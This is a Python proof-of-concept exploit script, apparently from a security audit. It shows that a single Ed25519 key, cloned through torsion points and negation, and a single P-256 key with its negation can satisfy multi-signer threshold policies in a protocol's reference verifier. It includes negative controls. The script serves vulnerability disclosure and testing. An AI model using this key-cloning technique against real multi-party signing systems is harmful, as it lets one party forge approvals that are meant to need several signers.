#!/usr/bin/env python3
"""
PoC for H-S1-01 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
Cryptographic Threshold & Key-Uniqueness Collapse in DeviceThresholdPolicy via
Ed25519 Mixed-Order + Sign-Negation (16-for-1 Key Cloning) and P-256 Negated-Point
Pairs (2-for-1 Key Cloning), plus SPEC-01 vs CONFORMANCE.md Ed25519 Subgroup Split.

Demonstrates against unmodified tools/seallink_ref.py and tools/seallink_verifier.py
with strict Draft 2020-12 JSON Schema validation ENABLED:
  1. ONE single Ed25519 secret scalar produces 16 pairwise-distinct valid public keys
     {±Q + T_i | i=0..7} (14 of which have composite order 2L/4L/8L, failing [L]P == O)
     that pass is_valid_ed25519_pubkey() AND satisfy a 16-of-16 DeviceThresholdPolicy
     in Tier1Verifier.verify_wire_bytes() for ALL THREE Ed25519 algorithms:
     `ed25519`, `ssh-ed25519`, and `fido2-eddsa`.
  2. ONE single NIST P-256 secret scalar d (with negated scalar n - d) produces 2
     pairwise-distinct compressed pubkeys (02||X and 03||X) satisfying a 2-of-2
     DeviceThresholdPolicy in Tier1Verifier.verify_wire_bytes() for BOTH `p256`
     and `fido2-es256`.
  3. Subgroup split: a prime-order verifier following CONFORMANCE.md §4.1 ([L]P == O)
     rejects the 14 mixed-order Ed25519 keys, whereas SPEC-01 §4.1 and tools/seallink_ref.py
     accept them.
  4. Negative controls: small-order points (the 8 torsion points) refuse WIRE_KEY;
     literal duplicate hex strings in pks[] refuse WIRE_MEMBER; tampered signatures
     refuse WIRE_SIGNATURE.
"""

from __future__ import annotations

import hashlib
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _find_ed25519_torsion_group() -> list[tuple[int, int, int, int]]:
    """Construct all 8 exact Ed25519 torsion points T_0..T_7 (order dividing 8)."""
    p = sl._ED_P
    t1 = None
    for y_cand in range(2, 100):
        x_cand = sl._ed_recover_x(y_cand, 0)
        if x_cand is None:
            continue
        pt = (x_cand, y_cand, 1, (x_cand * y_cand) % p)
        t = sl._ed_mul(pt, sl._ED_L)
        t2 = sl._ed_add(t, t)
        t4 = sl._ed_add(t2, t2)
        t8 = sl._ed_add(t4, t4)
        if not sl._ed_is_identity(t4) and sl._ed_is_identity(t8):
            t1 = t
            break
    assert t1 is not None, "failed to find order-8 Ed25519 torsion generator"
    torsion = [sl._ED_ID]
    for _ in range(7):
        torsion.append(sl._ed_add(torsion[-1], t1))
    assert len({sl._ed_encode_point(t) for t in torsion}) == 8
    return torsion


def _sign_ed25519_clone(msg: bytes, pk_hex: str, eff_scalar: int) -> str:
    """Produce a strict cofactorless ([S]B == R + [k]A) signature for a cloned key ±Q + T_i."""
    pub_b = bytes.fromhex(pk_hex)
    r_try = 1
    while True:
        r_pt = sl._ed_mul(sl._ED_B, r_try)
        r_b = sl._ed_encode_point(r_pt)
        k = int.from_bytes(hashlib.sha512(r_b + pub_b + msg).digest(), "little") % sl._ED_L
        if k % 8 == 0:
            s_val = (r_try + k * eff_scalar) % sl._ED_L
            sig_hex = (r_b + s_val.to_bytes(32, "little")).hex()
            assert sl.ed25519_verify(msg, pk_hex, sig_hex)
            return sig_hex
        r_try += 1


def main() -> None:
    assert sv.jsonschema_available(), "strict Draft 2020-12 jsonschema must be available"
    v_all = sv.Tier1Verifier(
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    torsion = _find_ed25519_torsion_group()

    # Single Ed25519 secret scalar a -> 16 distinct valid public keys {±Q + T_i}
    seed = sl.deterministic_ed25519_seed("h-s1-01-single-adversary-key")
    h = hashlib.sha512(seed).digest()
    a_scalar = int.from_bytes(h[:32], "little")
    a_scalar &= (1 << 254) - 8
    a_scalar |= 1 << 254
    q_pt = sl._ed_mul(sl._ED_B, a_scalar)
    neg_q_pt = ((-q_pt[0]) % sl._ED_P, q_pt[1], q_pt[2], (-q_pt[3]) % sl._ED_P)

    ed_clones: list[tuple[str, int, bool]] = []  # (pk_hex, eff_scalar, is_prime_order)
    for eff_s, base_pt in [(a_scalar % sl._ED_L, q_pt), ((-a_scalar) % sl._ED_L, neg_q_pt)]:
        for idx, t_i in enumerate(torsion):
            a_pt = sl._ed_add(base_pt, t_i)
            pk_hex = sl._ed_encode_point(a_pt).hex()
            # Reference verifier accepts ALL 16!
            assert sl.is_valid_ed25519_pubkey(pk_hex), f"expected ref to accept {pk_hex}"
            # CONFORMANCE.md §4.1 prime-order check [L]P == O rejects 14 of 16!
            is_prime = sl._ed_is_identity(sl._ed_mul(a_pt, sl._ED_L))
            assert is_prime == (idx == 0)
            ed_clones.append((pk_hex, eff_s, is_prime))

    ed_clones.sort(key=lambda x: x[0])
    assert len({c[0] for c in ed_clones}) == 16
    assert sum(1 for c in ed_clones if not c[2]) == 14

    inv_payload = {
        "action": "mail/send",
        "arguments": {
            "body_sha256": "33" * 32,
            "size_bytes": "42",
            "subject": "threshold collapse",
            "to": "bob@example.com",
        },
        "executor": {"key": sl.xonly_pubkey(sl.deterministic_privkey("exec")), "name": "id/mail-svc"},
        "exp": 1770000300,
        "genesis": v_all.pinned_genesis,
        "iat": 1770000000,
        "network": "main",
        "nonce": "99" * 32,
        "proof_path": [{"grant_id": "44" * 32}],
        "target": "mailbox:alice@example.com",
        "type": "seallink-invocation/1",
    }
    digest = sl.signing_digest(inv_payload)

    # 1a. 16-of-16 ed25519 satisfied by 1 secret key
    sigs_ed = [{"pk": pk, "sig": _sign_ed25519_clone(digest, pk, eff_s)} for pk, eff_s, _ in ed_clones]
    env_ed16 = {
        "payload": inv_payload,
        "signatures": {"policy": {"alg": "ed25519", "m": 16, "pks": [c[0] for c in ed_clones]}, "sigs": sigs_ed},
    }
    ok_ed16, _ = v_all.verify_wire_bytes(sl.jcs_encode(env_ed16))
    assert ok_ed16, "expected 16-of-16 ed25519 single-key exploit to pass verify_wire_bytes"

    # 1b. 16-of-16 ssh-ed25519 satisfied by the same 1 secret key
    ssh_msg = sl.sshsig_preimage(digest)
    sigs_ssh = [{"pk": pk, "sig": _sign_ed25519_clone(ssh_msg, pk, eff_s)} for pk, eff_s, _ in ed_clones]
    env_ssh16 = {
        "payload": inv_payload,
        "signatures": {"policy": {"alg": "ssh-ed25519", "m": 16, "pks": [c[0] for c in ed_clones]}, "sigs": sigs_ssh},
    }
    ok_ssh16, _ = v_all.verify_wire_bytes(sl.jcs_encode(env_ssh16))
    assert ok_ssh16, "expected 16-of-16 ssh-ed25519 single-key exploit to pass verify_wire_bytes"

    # 1c. 16-of-16 fido2-eddsa satisfied by the same 1 secret key
    rp_id = "example.com"
    ad = sl.fido2_make_authenticator_data(rp_id, flags=0x05, sign_count=1)
    cd = sl.fido2_make_client_data(digest, f"https://{rp_id}")
    fido_msg = ad + sl.sha256(cd)
    sigs_fido_ed = [
        {
            "authenticator_data_hex": ad.hex(),
            "client_data_hex": cd.hex(),
            "pk": pk,
            "sig": _sign_ed25519_clone(fido_msg, pk, eff_s),
        }
        for pk, eff_s, _ in ed_clones
    ]
    env_fido_ed16 = {
        "payload": inv_payload,
        "signatures": {
            "policy": {"alg": "fido2-eddsa", "m": 16, "pks": [c[0] for c in ed_clones], "rp_id": rp_id},
            "sigs": sigs_fido_ed,
        },
    }
    ok_fed16, _ = v_all.verify_wire_bytes(sl.jcs_encode(env_fido_ed16))
    assert ok_fed16, "expected 16-of-16 fido2-eddsa single-key exploit to pass verify_wire_bytes"

    # 2a. 2-of-2 P-256 satisfied by 1 secret key d and its negation (n - d)
    p256_sk = sl.deterministic_p256_privkey("h-s1-01-p256-single-key")
    neg_p256_sk = (sl._P256_N - int.from_bytes(p256_sk, "big")).to_bytes(32, "big")
    pk_pos = sl.p256_compressed_pubkey(p256_sk)
    pk_neg = sl.p256_compressed_pubkey(neg_p256_sk)
    assert pk_pos != pk_neg and pk_pos[2:] == pk_neg[2:]

    env_p256_2 = sl.sign_envelope(inv_payload, [p256_sk, neg_p256_sk], m=2, alg="p256")
    ok_p256_2, _ = v_all.verify_wire_bytes(sl.jcs_encode(env_p256_2))
    assert ok_p256_2, "expected 2-of-2 p256 single-key exploit to pass verify_wire_bytes"

    # 2b. 2-of-2 fido2-es256 satisfied by the same 1 secret key
    env_fido_p256_2 = sl.sign_envelope(
        inv_payload, [p256_sk, neg_p256_sk], m=2, alg="fido2-es256", rp_id=rp_id, origin=f"https://{rp_id}"
    )
    ok_fp256_2, _ = v_all.verify_wire_bytes(sl.jcs_encode(env_fido_p256_2))
    assert ok_fp256_2, "expected 2-of-2 fido2-es256 single-key exploit to pass verify_wire_bytes"

    # === NEGATIVE CONTROLS ===
    # NC1: All 8 pure small-order Ed25519 points MUST be rejected with WIRE_KEY
    for t_i in torsion:
        t_hex = sl._ed_encode_point(t_i).hex()
        assert not sl.is_valid_ed25519_pubkey(t_hex)
        env_small = {
            "payload": inv_payload,
            "signatures": {"policy": {"alg": "ed25519", "m": 1, "pks": [t_hex]}, "sigs": [{"pk": t_hex, "sig": "00" * 64}]},
        }
        assert v_all.verify_wire_bytes(sl.jcs_encode(env_small)) == (False, "WIRE_KEY")

    # NC2: Literal duplicate hex string in pks[] MUST be rejected at Step 8 (WIRE_MEMBER)
    env_dup = {
        "payload": inv_payload,
        "signatures": {
            "policy": {"alg": "ed25519", "m": 2, "pks": [ed_clones[0][0], ed_clones[0][0]]},
            "sigs": [sigs_ed[0], sigs_ed[0]],
        },
    }
    assert v_all.verify_wire_bytes(sl.jcs_encode(env_dup)) == (False, "WIRE_MEMBER")

    # NC3: Tampered signature byte on one of the 16 clones MUST refuse WIRE_SIGNATURE
    bad_sigs = [dict(s) for s in sigs_ed]
    bad_sigs[0]["sig"] = ("ff" if bad_sigs[0]["sig"][:2] != "ff" else "00") + bad_sigs[0]["sig"][2:]
    env_bad_sig = {
        "payload": inv_payload,
        "signatures": {"policy": {"alg": "ed25519", "m": 16, "pks": [c[0] for c in ed_clones]}, "sigs": bad_sigs},
    }
    assert v_all.verify_wire_bytes(sl.jcs_encode(env_bad_sig)) == (False, "WIRE_SIGNATURE")

    print("PASS H-S1-01: 16-for-1 Ed25519 (ed25519/ssh-ed25519/fido2-eddsa), 2-for-1 P-256 (p256/fido2-es256), subgroup split, and negative controls verified.")


if __name__ == "__main__":
    main()
